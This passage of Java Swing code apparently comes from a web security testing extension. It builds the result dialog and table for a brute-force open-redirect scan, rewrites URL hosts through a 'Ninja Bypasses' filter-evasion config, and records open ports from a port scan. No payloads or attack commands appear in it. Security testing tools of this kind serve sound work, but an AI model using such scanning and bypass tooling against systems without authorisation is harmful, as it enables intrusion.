        if (openRedirectTable == null) {
            return;
        }
        final int matchModelIndex = 4;
        DefaultTableCellRenderer r = new DefaultTableCellRenderer() {
            private final Color possibleRedirBg = new Color(198, 239, 206);

            @Override
            public Component getTableCellRendererComponent(JTable table, Object value,
                    boolean isSelected, boolean hasFocus, int row, int column) {
                Component c = super.getTableCellRendererComponent(table, value, isSelected, hasFocus, row, column);
                if (isSelected) {
                    return c;
                }
                int mi = table.convertColumnIndexToModel(column);
                if (mi == matchModelIndex) {
                    String s = value != null ? value.toString() : "";
                    if (!"—".equals(s)) {
                        c.setBackground(possibleRedirBg);
                    } else {
                        c.setBackground(table.getBackground());
                    }
                }
                return c;
            }
        };
        r.setOpaque(true);
        for (int vc = 0; vc < openRedirectTable.getColumnCount(); vc++) {
            if (openRedirectTable.convertColumnIndexToModel(vc) == matchModelIndex) {
                openRedirectTable.getColumnModel().getColumn(vc).setCellRenderer(r);
                break;
            }
        }
    }

    private void openOpenRedirectAttackDialog(String method, String url, String canary, int totalJobs, int threads) {
        if (openRedirectAttackDialog == null) {
            java.awt.Window owner = SwingUtilities.getWindowAncestor(this);
            openRedirectAttackDialog = new JDialog(owner, "Open redirect scan", Dialog.ModalityType.MODELESS);
            openRedirectAttackDialog.setLayout(new BorderLayout(5, 5));

            openRedirectAttackHeaderLabel = new JLabel();
            openRedirectAttackHeaderLabel.setFont(openRedirectAttackHeaderLabel.getFont().deriveFont(Font.BOLD));
            JPanel header = new JPanel(new BorderLayout(5, 5));
            header.add(openRedirectAttackHeaderLabel, BorderLayout.CENTER);
            JButton stopBtn = new JButton("Stop");
            stopBtn.addActionListener(e -> openRedirectStopRequested = true);
            JButton closeBtn = new JButton("Close");
            closeBtn.addActionListener(e -> openRedirectAttackDialog.setVisible(false));
            JPanel controls = new JPanel(new FlowLayout(FlowLayout.RIGHT, 4, 0));
            controls.add(stopBtn);
            controls.add(closeBtn);
            header.add(controls, BorderLayout.EAST);
            openRedirectAttackDialog.add(header, BorderLayout.NORTH);

            openRedirectTableModel = new RedirAttackTableModel();
            openRedirectTable = new JTable(openRedirectTableModel);
            openRedirectTable.setSelectionMode(ListSelectionModel.SINGLE_SELECTION);
            SortableTableHelper.install(openRedirectTable, 0, SortOrder.DESCENDING);
            openRedirectTable.getColumnModel().getColumn(0).setCellRenderer(SortableTableHelper.newViewRowNumberRenderer());
            installOpenRedirectMatchColumnGreenRenderer();
            JScrollPane tableScroll = new JScrollPane(openRedirectTable);
            tableScroll.setBorder(BorderFactory.createTitledBorder("Probe results (brute force)"));

            openRedirectRequestArea = new JTextArea(8, 60);
            openRedirectRequestArea.setEditable(false);
            openRedirectRequestArea.setFont(new Font("Monospaced", Font.PLAIN, 12));
            JScrollPane reqScroll = new JScrollPane(openRedirectRequestArea);
            reqScroll.setBorder(BorderFactory.createTitledBorder("Request"));

            openRedirectResponseArea = new JTextArea(8, 60);
            openRedirectResponseArea.setEditable(false);
            openRedirectResponseArea.setFont(new Font("Monospaced", Font.PLAIN, 12));
            JScrollPane respScroll = new JScrollPane(openRedirectResponseArea);
            respScroll.setBorder(BorderFactory.createTitledBorder("Response"));

            JSplitPane detailSplit = new JSplitPane(JSplitPane.HORIZONTAL_SPLIT, reqScroll, respScroll);
            detailSplit.setResizeWeight(0.5);
            JSplitPane mainSplit = new JSplitPane(JSplitPane.VERTICAL_SPLIT, tableScroll, detailSplit);
            mainSplit.setResizeWeight(0.4);
            openRedirectAttackDialog.add(mainSplit, BorderLayout.CENTER);

            openRedirectTable.getSelectionModel().addListSelectionListener(e -> {
                if (!e.getValueIsAdjusting()) {
                    updateOpenRedirectDetailFromSelection();
                }
            });
            openRedirectAttackDialog.setSize(950, 620);
            openRedirectAttackDialog.setResizable(true);
        }

        if (openRedirectTableModel != null) {
            openRedirectTableModel.clear();
        }
        if (openRedirectRequestArea != null) {
            openRedirectRequestArea.setText("");
        }
        if (openRedirectResponseArea != null) {
            openRedirectResponseArea.setText("");
        }

        if (openRedirectAttackHeaderLabel != null) {
            openRedirectAttackHeaderLabel.setText(String.format(
                    "Open redirect | canary=%s | probes=%d | threads=%d | [%s] %s",
                    canary, totalJobs, threads, method, url));
        }

        if (!openRedirectAttackDialog.isVisible()) {
            openRedirectAttackDialog.setLocationRelativeTo(SwingUtilities.getWindowAncestor(this));
            openRedirectAttackDialog.setVisible(true);
        } else {
            openRedirectAttackDialog.toFront();
        }
    }

    private void recordOpenRedirectRow(int index, String paramLabel, String payloadShort, String matchWhere,
                                       int status, long elapsedMs, int len, byte[] request, byte[] response) {
        if (openRedirectTableModel == null) {
            return;
        }
        openRedirectTableModel.addRow(new RedirAttackRow(SortKeys.next(), index, paramLabel, payloadShort, matchWhere,
                status, elapsedMs, len, request, response));
        if (openRedirectTable != null) {
            SortableTableHelper.refreshSort(openRedirectTable);
        }
    }

    private void updateOpenRedirectDetailFromSelection() {
        if (openRedirectTable == null || openRedirectTableModel == null) {
            return;
        }
        int viewRow = openRedirectTable.getSelectedRow();
        if (viewRow < 0) {
            return;
        }
        int modelRow = openRedirectTable.convertRowIndexToModel(viewRow);
        RedirAttackRow r = openRedirectTableModel.getRow(modelRow);
        if (r == null) {
            return;
        }
        if (openRedirectRequestArea != null) {
            openRedirectRequestArea.setText(r.request != null ? helpers.bytesToString(r.request) : "");
            openRedirectRequestArea.setCaretPosition(0);
        }
        if (openRedirectResponseArea != null) {
            openRedirectResponseArea.setText(r.response != null ? helpers.bytesToString(r.response) : "");
            openRedirectResponseArea.setCaretPosition(0);
        }
    }

    private static class RedirAttackRow {
        final long sortKey;
        final int index;
        final String paramLabel;
        final String payloadShort;
        final String matchWhere;
        final int status;
        final long elapsedMs;
        final int len;
        final byte[] request;
        final byte[] response;

        RedirAttackRow(long sortKey, int index, String paramLabel, String payloadShort, String matchWhere,
                       int status, long elapsedMs, int len, byte[] request, byte[] response) {
            this.sortKey = sortKey;
            this.index = index;
            this.paramLabel = paramLabel;
            this.payloadShort = payloadShort;
            this.matchWhere = matchWhere;
            this.status = status;
            this.elapsedMs = elapsedMs;
            this.len = len;
            this.request = request;
            this.response = response;
        }
    }

    private static class RedirAttackTableModel extends AbstractTableModel {
        private final String[] cols = {"#", "Req", "Param", "Payload", "Match", "Status", "ms", "Len"};
        private final List<RedirAttackRow> rows = new ArrayList<>();

        void clear() {
            int n = rows.size();
            if (n == 0) {
                return;
            }
            rows.clear();
            fireTableRowsDeleted(0, n - 1);
        }

        void addRow(RedirAttackRow r) {
            rows.add(r);
            int i = rows.size() - 1;
            fireTableRowsInserted(i, i);
        }

        RedirAttackRow getRow(int i) {
            if (i < 0 || i >= rows.size()) {
                return null;
            }
            return rows.get(i);
        }

        @Override
        public int getRowCount() {
            return rows.size();
        }

        @Override
        public int getColumnCount() {
            return cols.length;
        }

        @Override
        public String getColumnName(int column) {
            return cols[column];
        }

        @Override
        public Object getValueAt(int rowIndex, int columnIndex) {
            RedirAttackRow r = rows.get(rowIndex);
            switch (columnIndex) {
                case 0:
                    return r.sortKey;
                case 1:
                    return r.index;
                case 2:
                    return r.paramLabel;
                case 3:
                    return r.payloadShort;
                case 4:
                    return r.matchWhere;
                case 5:
                    return r.status < 0 ? "—" : String.valueOf(r.status);
                case 6:
                    return r.elapsedMs;
                case 7:
                    return r.len;
                default:
                    return "";
            }
        }

        @Override
        public Class<?> getColumnClass(int columnIndex) {
            switch (columnIndex) {
                case 0:
                    return Long.class;
                case 1:
                case 7:
                    return Integer.class;
                case 5:
                    return String.class;
                case 6:
                    return Long.class;
                case 2:
                case 3:
                case 4:
                    return String.class;
                default:
                    return Object.class;
            }
        }
    }

    /**
     * Apply Ninja Bypasses to a full URL by rewriting only the host portion.
     * Non-HTTP(S) schemes (e.g. file://, netdoc://) are returned unchanged.
     */
    private String applyBypassesToUrl(String url) {
        if (url == null) return null;
        String trimmed = url.trim();
        if (!(trimmed.startsWith("http://") || trimmed.startsWith("https://"))) {
            return trimmed;
        }
        try {
            java.net.URL u = new java.net.URL(trimmed);
            String host = u.getHost();
            if (host == null || host.isEmpty()) {
                return trimmed;
            }
            String newHost = NinjaBypassConfig.applyToHost(host);
            if (newHost == null || newHost.equals(host)) {
                return trimmed;
            }
            String scheme = u.getProtocol();
            int port = u.getPort();
            String pathAndQuery = u.getFile(); // path + query
            String ref = u.getRef();

            // Wrap IPv6 hosts in brackets if needed
            boolean needsBrackets = newHost.contains(":") && !newHost.startsWith("[") && !newHost.endsWith("]");
            String authorityHost = needsBrackets ? "[" + newHost + "]" : newHost;

            StringBuilder sb = new StringBuilder();
            sb.append(scheme).append("://").append(authorityHost);
            if (port != -1) {
                sb.append(":").append(port);
            }
            if (pathAndQuery != null && !pathAndQuery.isEmpty()) {
                if (!pathAndQuery.startsWith("/")) {
                    sb.append("/");
                }
                sb.append(pathAndQuery);
            }
            if (ref != null && !ref.isEmpty()) {
                sb.append("#").append(ref);
            }
            return sb.toString();
        } catch (Exception ignored) {
            return trimmed;
        }
    }

    /**
     * Record an open port in the results table.
     * Only open ports should be added via this helper.
     */
    private void recordOpenPort(int port, String note) {
        if (portResultModel == null) return;
        String service = COMMON_PORT_SERVICES.getOrDefault(port, "");
        portResultModel.addResult(port, service, note != null ? note : "");
        if (resultTable != null) {
            SortableTableHelper.refreshSort(resultTable);
        }
    }

    /**
     * Renders available parameters. Shows a trailing "+" button only for the selected row.
     * (The actual add action is still triggered by clicking the row.)
     */
    private class AvailableParamRenderer extends DefaultListCellRenderer {
        @Override
        public Component getListCellRendererComponent(JList<?> list, Object value, int index,
                                                      boolean isSelected, boolean cellHasFocus) {
            JLabel base = (JLabel) super.getListCellRendererComponent(list, value, index, isSelected, cellHasFocus);
            String text = value != null ? value.toString() : "";

            JPanel row = new JPanel(new BorderLayout());
            JLabel textLabel = new JLabel(text);
            textLabel.setForeground(base.getForeground());

            JButton plus = new JButton("+");
            plus.setMargin(new Insets(0, 8, 0, 8));
            plus.setPreferredSize(new Dimension(32, 18));
            plus.setFocusable(false);
            plus.setBorder(BorderFactory.createLineBorder(Color.GRAY));
            plus.setVisible(isSelected);

            row.setBackground(base.getBackground());
            row.add(textLabel, BorderLayout.CENTER);
            row.add(plus, BorderLayout.EAST);
            return row;
        }
    }
}
